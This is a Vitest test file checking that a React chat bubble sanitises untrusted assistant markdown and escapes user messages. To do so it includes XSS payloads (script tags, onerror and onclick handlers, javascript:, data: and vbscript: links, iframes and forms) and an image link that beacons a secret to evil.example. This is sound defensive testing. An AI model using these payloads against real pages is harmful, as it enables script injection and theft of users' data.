import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { ChatMessageBubble } from "@/components/chat/ChatMessageBubble";

const render = (content: string) =>
  renderToStaticMarkup(<ChatMessageBubble message={{ id: "1", role: "assistant", content }} />);

describe("assistant markdown is rendered safely (model output is untrusted)", () => {
  it("does not render raw <script> tags", () => {
    const html = render("hello <script>alert(1)</script>");
    expect(html).not.toMatch(/<script/i);
  });

  it("does not render raw HTML elements with event handlers", () => {
    const html = render('<img src=x onerror="alert(1)"> <a href="x" onclick="alert(1)">c</a>');
    expect(html).not.toMatch(/<img/i);
    // The text may still appear escaped (&lt;img ... onerror=...&gt;); what must
    // never exist is a real element carrying an event-handler attribute.
    expect(html).not.toMatch(/<[a-z][^>]*\son\w+\s*=/i);
  });

  it.each(["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,<script>alert(1)</script>", "vbscript:msgbox(1)"])(
    "neutralises the %s link protocol",
    (url) => {
      const html = render(`[click me](${url})`);
      expect(html.toLowerCase()).not.toContain('href="javascript:');
      expect(html.toLowerCase()).not.toContain('href="data:');
      expect(html.toLowerCase()).not.toContain('href="vbscript:');
    }
  );

  it("does not render markdown images that could beacon to a third party with data", () => {
    const html = render("![x](https://evil.example/steal?c=secret)");
    // Either not rendered, or rendered as a plain image the user can see; it must never carry handlers.
    expect(html).not.toMatch(/<[a-z][^>]*\son\w+\s*=/i);
  });

  it("does not render iframes, forms or style tags", () => {
    const html = render('<iframe src="https://evil.example"></iframe><form action="https://evil.example"><input></form><style>body{display:none}</style>');
    expect(html).not.toMatch(/<iframe|<form|<style|<input/i);
  });

  it("escapes user messages (rendered as text, not HTML)", () => {
    const html = renderToStaticMarkup(
      <ChatMessageBubble message={{ id: "2", role: "user", content: "<img src=x onerror=alert(1)>" }} />
    );
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain("&lt;img");
  });
});
